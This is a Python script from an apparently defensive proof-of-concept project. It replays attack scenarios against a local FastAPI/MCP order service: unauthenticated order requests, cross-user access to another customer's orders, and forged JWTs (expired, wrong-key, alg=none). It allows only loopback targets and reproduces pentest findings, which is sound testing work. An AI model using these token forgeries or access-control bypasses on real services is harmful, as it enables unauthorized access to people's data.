"""Send attack scenarios A1-A4 to a LOCAL app, through Burp Proxy by default.

Usage (start the app on 127.0.0.1:8000 first):
    uv run python attacks/run_attacks.py --target vulnerable
    uv run python attacks/run_attacks.py --target secure
    uv run python attacks/run_attacks.py --target secure --no-proxy

Only loopback targets are allowed: this script is for the POC's own demo service.

RESPONSIBLE USE: run this only against systems you own or are explicitly authorized
to test. It exists to reproduce the findings in docs/pentest-report.md and to check
your own FastAPI apps for the same misconfiguration.
"""

import argparse
import json
import time
from dataclasses import dataclass
from urllib.parse import urlparse

import httpx
import jwt

from order_mcp_poc.auth import JwtCodec
from order_mcp_poc.config import Settings

MCP_HEADERS = {"Accept": "application/json, text/event-stream", "Content-Type": "application/json"}
LOOPBACK = {"127.0.0.1", "localhost", "::1"}


@dataclass
class Result:
    attack: str
    request: str
    status: int
    outcome: str


def rpc(name: str, arguments: dict) -> dict:
    return {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


def summarize(response: httpx.Response) -> str:
    if response.status_code != 200:
        return f"HTTP {response.status_code}"
    lines = [
        ln.removeprefix("data: ") for ln in response.text.splitlines() if ln.startswith("data: ")
    ]
    body = json.loads(lines[-1]) if lines else response.json()
    if isinstance(body, dict) and "result" in body:
        result = body["result"]
        if result.get("isError"):
            return "tool error: " + " ".join(result["content"][0]["text"].split())[:60]
        return "DATA: " + json.dumps(result.get("structuredContent"), ensure_ascii=False)[:90]
    return "DATA: " + json.dumps(body, ensure_ascii=False)[:90]


def forged_tokens(settings: Settings) -> dict[str, str]:
    now = int(time.time())
    base = {"sub": "bob", "iss": settings.jwt_issuer, "aud": settings.jwt_audience, "iat": now}
    secret = settings.jwt_secret.get_secret_value()
    return {
        "expired": jwt.encode(base | {"exp": now - 60}, secret, algorithm="HS256"),
        "wrong-key": jwt.encode(base | {"exp": now + 60}, "attacker-guess-" * 3, algorithm="HS256"),
        "alg-none": jwt.encode(base | {"exp": now + 60}, None, algorithm="none"),
    }


def run(target: str, base: str, client: httpx.Client, settings: Settings) -> list[Result]:
    alice = JwtCodec(settings).issue("alice")
    results: list[Result] = []

    def mcp(attack: str, label: str, body: dict, token: str | None = None) -> None:
        headers = MCP_HEADERS | ({"Authorization": f"Bearer {token}"} if token else {})
        response = client.post(f"{base}/mcp", headers=headers, json=body)
        results.append(Result(attack, label, response.status_code, summarize(response)))

    rest_path = "/customers/bob/orders" if target == "vulnerable" else "/me/orders"
    response = client.get(f"{base}{rest_path}")
    results.append(
        Result("A1", f"GET {rest_path} (no token)", response.status_code, summarize(response))
    )

    if target == "vulnerable":
        mcp(
            "A2",
            "MCP list_customer_orders(bob) (no token)",
            rpc("list_customer_orders", {"customer_id": "bob"}),
        )
        mcp(
            "A2",
            "MCP get_customer_order(bob, 2002) (no token)",
            rpc("get_customer_order", {"customer_id": "bob", "order_id": 2002}),
        )
    else:
        mcp("A2", "MCP list_my_orders (no token)", rpc("list_my_orders", {}))
        mcp(
            "A3",
            "MCP list_my_orders(user=bob) as alice",
            rpc("list_my_orders", {"user": "bob"}),
            alice,
        )
        mcp("A3", "MCP get_my_order(2002) as alice", rpc("get_my_order", {"order_id": 2002}), alice)
        for name, token in forged_tokens(settings).items():
            mcp("A4", f"MCP list_my_orders ({name} JWT)", rpc("list_my_orders", {}), token)
        mcp("OK", "MCP list_my_orders as alice (legit)", rpc("list_my_orders", {}), alice)
    return results


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument("--target", choices=["vulnerable", "secure"], required=True)
    parser.add_argument("--base-url", default="http://127.0.0.1:8000")
    parser.add_argument("--proxy", default="http://127.0.0.1:8080", help="Burp Proxy listener")
    parser.add_argument("--no-proxy", action="store_true")
    args = parser.parse_args(argv)

    if urlparse(args.base_url).hostname not in LOOPBACK:
        parser.error("only loopback targets are allowed")

    proxy = None if args.no_proxy else args.proxy
    with httpx.Client(proxy=proxy, timeout=10, trust_env=False) as client:
        results = run(args.target, args.base_url, client, Settings())

    print(f"\n== {args.target.upper()} app @ {args.base_url}  (proxy: {proxy or 'none'})\n")
    for r in results:
        print(f"[{r.attack}] {r.request:<48} -> {r.status}  {r.outcome}")
    print()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
